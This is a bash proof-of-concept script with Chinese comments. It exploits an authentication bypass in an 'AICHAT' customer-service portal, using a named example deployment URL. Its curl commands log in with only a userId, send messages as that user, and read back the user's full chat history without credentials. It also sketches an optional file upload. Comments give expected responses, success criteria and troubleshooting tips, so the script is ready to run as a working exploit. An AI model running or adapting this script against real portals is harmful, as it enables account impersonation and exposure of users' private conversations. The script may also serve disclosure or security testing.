#!/usr/bin/env bash
# AICHAT 客服门户 userId 即凭证 认证绕过 PoC
# 用法: bash aichat_userid_auth_bypass.sh <BASE_URL> [USER_ID]
# 例:   bash aichat_userid_auth_bypass.sh https://ceo8hk.minigame10.work 1
set -u
BASE="${1:?usage: $0 <BASE_URL> [USER_ID]}"
UID_="${2:-1}"
BASE="${BASE%/}"

echo "=== [0] 负控：确认 userId 是精确字符串匹配（应 500 User ID not found） ==="
for bad in "${UID_}'" "0${UID_}" "88000"; do
  printf '  userId=%-8s -> ' "$bad"
  curl -s -o /dev/null -w '%{http_code}\n' \
    -X POST "$BASE/shared_files/handlers/login_handler.php" \
    -H 'Content-Type: application/json' \
    --data "{\"userId\":\"$bad\",\"game_type\":32}"
done

echo
echo "=== [1] 登录（无密码/无验证码/无 token） ==="
curl -s -D- \
  -X POST "$BASE/shared_files/handlers/login_handler.php" \
  -H 'Content-Type: application/json' \
  --data "{\"userId\":\"$UID_\",\"game_type\":32}"
# 命中判据: HTTP 200 且 body 含 "Login successful"
#   预期: {"status":"success","status_code":200,"message":"Login successful","data":{"username":"<N>"}}

echo
echo "=== [2] 以 userId=$UID_ 身份发言（会写入其会话并触发 AI 回复） ==="
curl -s -N -D- \
  -X POST "$BASE/aichat/api/chat.php?userId=$UID_" \
  -H 'Content-Type: application/json' \
  --data '{"message":"hi","attachments":[],"session_id":null,"new_chat":true}'
# 命中判据: SSE 出现 "event: done" 且 data 含 session_id / last_message_id
#   预期: event: done
#         data: {"session_id":2,"last_message_id":138}

echo
echo "=== [3] 全新无 Cookie 会话回读该 userId 的完整历史 ==="
curl -s -D- "$BASE/aichat/api/history.php?userId=$UID_"
# 命中判据: HTTP 200 且 messages[] 里能看到步骤 2 发的 "hi" 与 assistant 回复
#   预期: {"session_id":2,"session_status":"active","messages":[{"id":137,"role":"user","content":"hi"},{...}]}

echo
echo "=== [4] 附件投递（可选）：先 login 拿 PHPSESSID，再带 userId 上传 ==="
# curl -s -c /tmp/aichat.jar -X POST "$BASE/shared_files/handlers/login_handler.php" \
#      -H 'Content-Type: application/json' --data "{\"userId\":\"$UID_\"}"
# curl -s -b /tmp/aichat.jar -F "file=@./x.txt" "$BASE/<upload endpoint>?userId=$UID_"

# ---------------------------------------------------------------------------
# 判定汇总
#   [1] 200 + Login successful  -> 无凭证登录成立
#   [2] event: done             -> 可以该身份写入（会话被污染/冒用）
#   [3] 200 + 历史含步骤 2 内容 -> 匿名回读成立（可不登录只做此步）
#   [0] 三条都 500              -> userId 确为唯一凭证；若某条 200 才说明有归一化
#
# 常见失败原因
#   - 路径前缀错（统一 404/HTML）：该部署不是 /shared_files + /aichat/api 结构，
#     去门户首页 JS 里搜 "login_handler"、"history.php" 重新确认。
#   - 一律 500 User ID not found：试的 ID 没注册；改用小数字序列，
#     别用 01 / 001 / 1'（非归一化）。
#   - 200 但 body 是 HTML：Content-Type 漏了 application/json。
#   - 加了 Cookie 反而异常：history.php 只认 URL 上的 userId，
#     别复用别的身份的 PHPSESSID 做只读。
# ---------------------------------------------------------------------------